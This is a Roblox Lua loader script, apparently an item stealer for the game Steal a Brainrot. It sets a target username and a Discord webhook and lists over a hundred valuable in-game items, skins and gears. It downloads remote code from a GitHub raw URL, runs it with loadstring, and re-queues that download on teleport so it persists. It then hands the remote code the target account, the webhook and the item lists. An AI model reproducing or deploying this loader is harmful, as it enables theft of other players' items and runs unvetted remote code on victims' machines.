local TARGET_USER = "Coe_talyson"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1573139431819452456/AVCYJBCatk_leesuTN7_9xqcibHYOjyGjdR18byDdl-u2__MY1C3Ua7J8GIB25se9vyj"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Arca Bros"] = true,
    ["Dragon Frostini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Meowl"] = true,
    ["Strawberry Elephant"] = true,
    ["Skibidi Toilet"] = true,
    ["Los Dragons"] = true,
    ["Gold and Diamond"] = true,
    ["La Craft Machine"] = true,
    ["John Pork"] = true,
    ["Capitano Americano"] = true,
    ["Headless Horseman"] = true,
    ["Rhino Helicopterino"] = true,
    ["Sammyni Cakini"] = true,
    ["Los Hackers"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Jelly Moby"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["Bunny and Eggy"] = true,
    ["Burguro and Fryuro"] = true,
    ["Capitano Moby"] = true,
    ["Celestial Pegasus"] = true,
    ["Cloverat Clapat"] = true,
    ["Cooki and Milki"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Hopilikalika Hopilikalako"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Ketupat Bros"] = true,
    ["La Food Combinasion"] = true,
    ["La Secret Combinasion"] = true,
    ["Los Amigos"] = true,
    ["Pizza and Ranch"] = true,
    ["Bumbatron"] = true,
    ["S'more Serat"] = true,
    ["Queen Bee"] = true,
    ["Yetimatic"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Sekolahs"] = true,
    ["Love Love Bear"] = true,
    ["Lovin Rose"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Spooky and Pumpky"] = true,
    ["Tralaledon"] = true,
    ["La Fuse Machine"] = true,
    ["Nachorilla"] = true,
    ["Polaroidini"] = true,
    ["Sammyni Truckini"] = true,
    ["Machine Bros"] = true,
    ["Skelly and Coffy"] = true,
    ["Sammyni Bros"] = true,
    ["Flying Dutchman"] = true,
    ["Medusini and Demonini"] = true,
    ["Puppetmaster"] = true,
    ["Cabin Bros"] = true,
    ["Scary Bros"] = true,
    ["Scorpi Bros"] = true,
    ["Sammyni Spookyni"] = true,
    ["Tang Bros"] = true,
    ["Tang Tang Krampulang"] = true,
    ["Los Keymen"] = true,
    ["Keyman"] = true,
    ["Gingee and Tree"] = true,
    ["Jolly Moby"] = true,
    ["Krampus"] = true,
    ["X-Mas Spirit"] = true,
    ["Tic Bros"] = true,
    ["Ball Bros"] = true,
    ["Kitsune"] = true,
    ["Papafrito"] = true,
    ["Scarino Crowino"] = true,
    ["Scorpi Inferni"] = true,
    ["Los Chillis"] = true,
    ["Cola Cat"] = true,
    ["Guest 666"] = true
}

local TargetBaseSkins = {
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Reaper Base"] = true,
    ["Honey Bee"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Bloodmoon Hammer"] = true,
    ["Candy Sentry"] = true,
    ["Cupid's Wings"] = true,
    ["Rainbow Hammer"] = true,
    ["Lava Blaster"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Waverider"] = true,
    ["Yin Yang Lamp"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)